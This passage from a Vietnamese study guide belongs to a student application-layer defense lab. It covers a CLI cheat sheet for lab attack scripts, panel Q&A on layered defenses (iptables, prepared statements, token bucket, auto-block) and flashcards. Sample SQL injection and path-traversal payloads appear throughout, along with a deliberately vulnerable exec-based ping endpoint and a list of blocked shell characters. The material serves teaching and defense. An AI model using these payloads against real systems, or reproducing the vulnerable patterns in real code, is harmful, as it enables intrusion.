| **EC-05** | IP vừa hết hạn ban gọi `recordViolation()` trước khi gọi `listBlocked()` bị tính lại điểm cũ gây tái ban sớm | Gọi `pruneExpired(nowMs)` ngay **đầu hàm** `recordViolation()` và xóa lịch sử vi phạm khi lệnh ban hết hạn. |
| **EC-06** | Flood hàng nghìn IP giả mạo trong `< 30s` làm phình RAM của Map `buckets` | Áp dụng trần `MAX_TRACKED_BUCKETS = 2000` với cơ chế xóa FIFO các bucket cũ nhất. |
| **EC-07** | Bắn Telemetry mật độ cao mở quá nhiều socket làm cạn FD (`ulimit -n`) | Dùng `http.Agent`/`https.Agent` có `keepAlive` + `maxSockets: 16` + giới hạn `MAX_INFLIGHT_TELEMETRY = 64` (đếm `dropped_count`). |

---

## 6. BẢNG LỆNH THỰC NGHIỆM & KIỂM CHỨNG NHANH (CLI CHEAT SHEET)

```bash
# 1. Chạy so sánh 2 vòng (Khiên TẮT vs Khiên BẬT) — Rất tiện để tự ôn và demo
node scripts/attack-l7.mjs --compare --target http://127.0.0.1:18000

# 2. Chạy bản demo tinh gọn cho hội đồng (SQLi + Heavy CPU DoS)
node scripts/attack-l7.mjs --demo --target http://127.0.0.1:18000

# 3. Chạy từng kịch bản tấn công độc lập
node scripts/attack-l7.mjs --sqli        # 1. SQL Injection
node scripts/attack-l7.mjs --cmd         # 2. OS Command Injection
node scripts/attack-l7.mjs --traversal   # 3. Path Traversal
node scripts/attack-l7.mjs --exfil       # 4. Confidential Document Leak (Flag)
node scripts/attack-l7.mjs --dos         # 5. Heavy CPU DoS (SHA-256)
node scripts/attack-l7.mjs --brute       # 6. Low-rate Brute Force (1 req/s)
node scripts/attack-l7.mjs --all         # Chạy toàn bộ 6 kịch bản

# 4. Chạy vòng lặp tấn công liên tục xen kẽ ClientBot (trên LAN 3 máy)
node scripts/attack-l7.mjs --continuous --target http://<IP_MAY_1>:18000 --speed normal

# 5. Bật/tắt Khiên L3 & Quản lý IP Blocklist từ CLI
node scripts/attack-l7.mjs --status
node scripts/attack-l7.mjs --enable                  # Bật Master L3
node scripts/attack-l7.mjs --disable                 # Tắt Master L3
node scripts/attack-l7.mjs --toggle anti_sqli        # Đảo riêng 1 cờ con
node scripts/attack-l7.mjs --auto-block on           # Bật Auto-Block IP L7
node scripts/attack-l7.mjs --blocklist               # Xem IP đang bị chặn
node scripts/attack-l7.mjs --unblock-ip <IP>         # Gỡ chặn IP

# 6. Kiểm chứng L3 độc lập (L1/L2 TẮT) & Reset 1-Chạm đồng bộ LAN (16/16 PASS)
node scripts/verify-l3-defense-lan.mjs --target http://<IP_MAY_1>:18000 --godview http://<IP_MAY_3>:14000
node scripts/reset-target.mjs --target http://<IP_MAY_1>:18000 --godview http://<IP_MAY_3>:14000 --verify
```

---

## 7. BỘ CÂU HỎI PHẢN BIỆN HỘI ĐỒNG (Q&A CHUẨN HÓA)

### Câu 1: *"Tại sao đã bật Tường lửa mạng L1 (`iptables`) và Khiên HĐH L2 (`tcp_syncookies`), hệ thống vẫn bị tấn công SQL Injection và Low-rate Brute-force?"*
> **Trả lời:** Vì `iptables` (L1) và `tcp_syncookies` (L2) hoạt động ở tầng Mạng/Vận chuyển (L3/L4 OSI), chỉ kiểm tra IP/TCP header và lưu lượng gói tin theo ngưỡng thể tích (ví dụ `50 SYN/giây`). Đòn SQLi (`admin' --`) và Low-rate Brute-force (`~1 req/s`) đi trên phiên TCP hoàn toàn hợp lệ và tốc độ rất thấp nên lọt qua cả L1 lẫn L2. Chỉ có **Khiên L3 tại Tầng Ứng dụng** hiểu ngữ nghĩa HTTP/SQL mới chặn được bằng **Prepared Statements** và **Token Bucket Rate Limiting** theo endpoint `/api/auth/login`.

### Câu 2: *"Prepared Statements chống SQL Injection hoạt động theo nguyên lý gì? Có khác gì so với việc tự dùng regex lọc dấu nháy đơn `'`?"*
> **Trả lời:**
> - **Lọc dấu nháy đơn (Blacklist/Regex)** chỉ là phòng vệ bề mặt: dễ bị bypass bởi các kỹ thuật encoding/biến thể cú pháp, đồng thời gây lỗi với dữ liệu hợp lệ (ví dụ tên người dùng `O'Brien`).
> - **Prepared Statement (`WHERE username = ? AND password = ?`)** giải quyết tận gốc bằng cách tách rời **biên dịch cú pháp SQL (AST Parsing)** khỏi **nạp dữ liệu (Parameter Binding)**. Dữ liệu người dùng chỉ được gán vào vị trí tham số kiểu chuỗi thuần, **không bao giờ được thông dịch như mã lệnh SQL**.

### Câu 3: *"Khi bị OS Command Injection ở `/api/system/network-ping`, nếu lập trình viên quên bật Input Sanitization (L3) thì hệ thống có chặn được Reverse Shell không?"*
> **Trả lời:** Có, đó là ý nghĩa của **Phòng thủ Chiều sâu (Defense-in-Depth)**. Khi Khiên L3 bị tắt nhưng **Khiên L2 (HĐH)** đang bật, tiến trình web chạy dưới tài khoản bị giới hạn shell `/usr/sbin/nologin` kết hợp `cgroups v2` (`pids.max = 50`) và `ulimit -n`. Nhân Linux sẽ ngăn cản việc khởi tạo tiến trình shell tương tác và hạn chế leo thang, làm đứt gãy Kill Chain ngay tại Bước 3. Ngoài ra, về mặt code an toàn thực tế, cần thay `child_process.exec` bằng `execFile('ping', ['-c', '1', host])` để không gọi qua `/bin/sh`.

### Câu 4: *"Vì sao nhóm chọn thuật toán Token Bucket có trọng số (và trước đó là Sliding Window) thay vì Fixed Window cho Rate Limiting?"*
> **Trả lời:**
> - **Fixed Window** có nhược điểm lớn là *Boundary Burst* (kẻ tấn công có thể gửi 10 request ở giây `4.9` và 10 request ở giây `5.1`, tạo ra 20 request trong `0.2s` — gấp đôi ngưỡng cho phép).
> - **Token Bucket theo `(IP, scope)`** khắc phục triệt để vì nạp token liên tục theo thời gian thực, độ phức tạp **$O(1)$ thời gian & $O(1)$ bộ nhớ** cho mỗi IP, hỗ trợ **trọng số chi phí CPU (`cost = 1/2/3`)** cho endpoint `/reports/analytics` nặng, và tách riêng scope để DoS báo cáo không khóa nhầm API khác.

### Câu 5: *"Cơ chế tự động chặn IP (Auto-Block L7) hoạt động thế nào? Nếu kẻ tấn công gửi request nặng hoặc kích hoạt Auto-Block thì có làm khóa nhầm God-View (Máy 3) hoặc người dùng hợp lệ không?"*
> **Trả lời:**
> - Hệ thống dùng mô hình **Weighted Exponential Decay** (trọng số từ `6` đến `12` theo luật, thời gian bán rã `15s`, ngưỡng `30 điểm` → ban IP `60s`). Nhờ có suy giảm theo thời gian, người dùng thật gõ nhầm mật khẩu vài lần rải rác sẽ không bị ban nhầm.
> - Đối với Máy 3 (God-View) và Admin: `L7IpBlockGuard` có danh sách **Control-Plane Whitelist** (`/health`, `/api/defense/*`, `/api/system/health`, `/api/system/reset`, `/api/system/ping`) nên **không bao giờ tự khóa** kênh giám sát và điều khiển.

### Câu 6: *"Hệ thống phát hiện tấn công tầng ứng dụng bằng AI hay Rule-based? Làm sao chống kẻ tấn công mã hóa payload (`%252e%252e%252f`) để lách luật?"*
> **Trả lời:** Nhóm dùng **Rule-based Detection minh bạch** gồm **6 luật L7** (`L7-SQLI-001`, `L7-CMDI-001`, `L7-TRAV-001`, `L7-EXFIL-001`, `L7-DOS-001`, `L7-BRUTE-001`) có ngưỡng và pattern rõ ràng (chưa dùng AI hộp đen; đưa AI Anomaly Detection vào Hướng phát triển). Để chống bypass bằng mã hóa, mọi đầu vào đều đi qua hàm **`normalizeInputForL7()`** thực hiện **multi-pass URL decode** (tối đa 3 vòng), xử lý **Null Byte (`%00`)** và thu gọn **SQL block comment (`/*...*/`)** trước khi so khớp luật.

### Câu 7: *"Trong NestJS, Guard chạy trước Interceptor — vậy khi `L7IpBlockGuard` chặn IP bằng `HTTP 403` thì `TelemetryInterceptor` không chạy, làm sao God-View vẫn nhận được log chặn?"*
> **Trả lời:** Đúng là theo vòng đời NestJS (`Guards → Interceptors → Pipes → Controller`), khi Guard ném ngoại lệ `403`, request sẽ không đi vào `TelemetryInterceptor`. Vì vậy trong `L7IpBlockGuard` (file `l7-ip-block.guard.ts`), nhóm đã gọi trực tiếp hàm `sendTelemetryPayload()` với đầy đủ `rule_id`, `attack_tag`, `defense_action: 'blocked'` và metadata `l7_ip_ban: true` **ngay trước khi throw `HttpException(403)`**, đảm bảo God-View không bị mất góc quan sát.

### Câu 8: *"Heavy CPU DoS chạy băm SHA-256 trên Event Loop đơn luồng của Node.js — nếu đang bị DoS mà bấm Reset Lab 1-Chạm thì server có bị treo không?"*
> **Trả lời:** Không bị treo nhờ 3 biện pháp kết hợp trong `ReportsService`:
> 1. **Yield Event Loop định kỳ:** Cứ sau mỗi `2,500` vòng băm SHA-256, vòng lặp nhường CPU bằng `setImmediate` để server vẫn tiếp nhận được lệnh `/api/system/reset` hay `/api/system/health`.
> 2. **Load Shedding (`EC-02`):** Giới hạn tối đa `16` heavy jobs đồng thời, vượt ngưỡng trả `HTTP 503` ngay.
> 3. **Cơ chế hủy tức thời (`resetGeneration`):** Khi gọi Reset, `cancelActiveJobs()` tăng biến thế hệ `resetGeneration`, mọi vòng băm đang chạy dở lập tức thoát vòng lặp, giúp SLA Reset luôn đạt **$< 100\text{ms}$** (yêu cầu $< 3\text{s}$).

---

## 8. BÀI TEST TỰ KIỂM TRA NHANH (10 CÂU FLASHCARDS)

Hãy tự trả lời trước rồi bấm mở đáp án để kiểm tra độ thuộc bài!

**Câu 1:** 6 mã luật phát hiện tầng ứng dụng (`L7-*-001`) trong dự án gồm những mã nào?
<details><summary>Xem đáp án</summary>
<code>L7-SQLI-001</code> (SQL Injection), <code>L7-CMDI-001</code> (OS Command Injection), <code>L7-TRAV-001</code> (Path Traversal), <code>L7-EXFIL-001</code> (Confidential Document Exfiltration), <code>L7-DOS-001</code> (Heavy CPU DoS), <code>L7-BRUTE-001</code> (Low-Rate Brute Force & Rate Limit Abuse).
</details>

**Câu 2:** Payload `admin' --` hoạt động như thế nào khi `anti_sqli = false`? Trả về mã HTTP gì khi TẮT và khi BẬT khiên?
<details><summary>Xem đáp án</summary>
Dấu <code>'</code> đóng chuỗi username và <code>--</code> comment toàn bộ phần kiểm tra mật khẩu <code>AND password = '...'</code>. Khi TẮT trả <b>200 OK</b> (cấp JWT Admin 30 ngày); khi BẬT (Prepared Statement <code>?</code>) trả <b>401 Unauthorized</b>.
</details>

**Câu 3:** Trong `system.controller.ts`, lỗ hổng OS Command Injection nằm ở hàm/endpoint nào và danh sách ký tự shell bị chặn gồm những ký tự gì?
<details><summary>Xem đáp án</summary>
Endpoint <code>GET /api/system/network-ping?host=...</code> dùng <code>child_process.exec("ping -c 1 " + host)</code>. Khi khiên bật, chặn 10 ký tự: <code>;</code>, <code>|</code>, <code>&amp;</code>, <code>`</code>, <code>$</code>, <code>(</code>, <code>)</code>, <code>&gt;</code>, <code>&lt;</code>, <code>\n</code> và trả <b>400 Bad Request</b> (<code>L3_COMMAND_INJECTION_BLOCKED</code>).
</details>

**Câu 4:** Khác biệt giữa kịch bản Path Traversal (`L7-TRAV-001`) và Rò rỉ tài liệu mật (`L7-EXFIL-001`) là gì? Mã HTTP chặn tương ứng?
<details><summary>Xem đáp án</summary>
- <b>Path Traversal</b> (<code>/api/files/download?name=../../package.json</code>): Lợi dụng chuỗi điều hướng <code>../</code> thoát khỏi thư mục <code>/data/public</code> → Chặn bằng <b>400 Bad Request</b> (<code>L3_INPUT_SANITIZATION_ACTIVE</code>).<br>
- <b>Confidential Exfiltration</b> (<code>/api/documents/5/download</code>): Truy cập trực tiếp ID tài liệu gắn cờ <code>is_confidential = 1</code> (lỗi IDOR/Broken Access Control) → Chặn bằng <b>403 Forbidden</b> (<code>L3_CONFIDENTIAL_POLICY_ACTIVE</code>).
</details>

**Câu 5:** Tại sao Low-Rate Brute Force (`1 req/s`) có thể vượt qua Khiên L1 (`iptables`)?
<details><summary>Xem đáp án</summary>
Vì <code>iptables</code> ở L1 cấu hình ngưỡng chống bão thể tích (volumetric) ở mức <b>50 gói SYN/giây</b> và không đọc nội dung HTTP. Lưu lượng 1 req/s nằm sâu dưới ngưỡng nên đi qua L1 trót lọt; chỉ Khiên L3 theo dõi logic đăng nhập thất bại và Token Bucket ở <code>/api/auth/login</code> mới chặn được (<b>429</b> / <b>403 Auto-Block</b>).
</details>

**Câu 6:** Trong `DynamicRateLimitGuard`, một request `/api/reports/analytics?iterations=150000` tiêu tốn bao nhiêu token trong Token Bucket?
<details><summary>Xem đáp án</summary>
Tốn <b>3 tokens</b> (vì <code>iterations &gt;= 100,000</code> có <code>cost = 3</code>; từ <code>50,000</code> đến dưới <code>100,000</code> có <code>cost = 2</code>; dưới <code>50,000</code> có <code>cost = 1</code>). Với dung lượng mặc định 10 tokens / 5s, chỉ gửi 4 request nặng liên tiếp là chạm ngưỡng <b>HTTP 429</b>.
</details>

**Câu 7:** Khi bật `auto_block`, cần bao nhiêu điểm rủi ro (`scoreThreshold`) để IP bị tự động ban? 3 đòn SQLi liên tiếp có bị ban ngay không?
<details><summary>Xem đáp án</summary>
Ngưỡng mặc định là <code>violationThreshold × 10 = 3 × 10 = 30 điểm</code>. Trọng số của <code>L7-SQLI-001</code> là <b>12</b> → 3 đòn liên tiếp đạt ~<b>36 điểm &gt;= 30</b> → <b>Bị tự động ban ngay 60 giây</b> (trả <code>HTTP 403</code>).
</details>

**Câu 8:** Khi gọi `POST /api/defense/toggle` (đảo `l3_master`), cờ `auto_block` có tự động đổi theo không?
<details><summary>Xem đáp án</summary>
<b>Không.</b> <code>toggleMaster()</code> chỉ đồng bộ 3 cờ cốt lõi (<code>anti_sqli</code>, <code>rate_limit</code>, <code>input_sanitization</code>). Cờ <code>auto_block</code> được điều khiển độc lập để có thể kiểm thử chế độ Auto-Block riêng lẻ.
</details>

**Câu 9:** Nếu Attacker gửi payload mã hóa 2 lần `%252e%252e%252fetc%252fpasswd` hoặc chèn comment `UNION/**/SELECT`, bộ luật L7 xử lý thế nào?
<details><summary>Xem đáp án</summary>
Hàm <code>normalizeInputForL7()</code> chạy <b>multi-pass URL decode</b> (tối đa 3 lần), tự gắn nhãn <code>encoding_bypass_detected</code> nếu <code>decodeDepth &gt;= 2</code>, loại bỏ Null Byte (<code>%00</code>), và tạo bản <code>collapsed</code> rút gọn <code>/*...*/</code> thành khoảng trắng để regex vẫn bắt chính xác.
</details>

**Câu 10:** Khi chạy `POST /api/system/reset`, tại sao SQLite cần thực thi lệnh `DELETE FROM sqlite_sequence`?
<details><summary>Xem đáp án</summary>
Để đưa bộ đếm khóa chính <code>AUTOINCREMENT</code> của các bảng (như <code>products</code>, <code>documents</code>, <code>orders</code>...) quay về <code>1</code> trước khi re-seed. Nếu không xóa, ID tự tăng mới sẽ lệch khỏi ID khóa ngoại (ví dụ tài liệu mật không còn là ID <code>5</code>) hoặc gây lỗi <code>FOREIGN KEY constraint failed</code>.
</details>
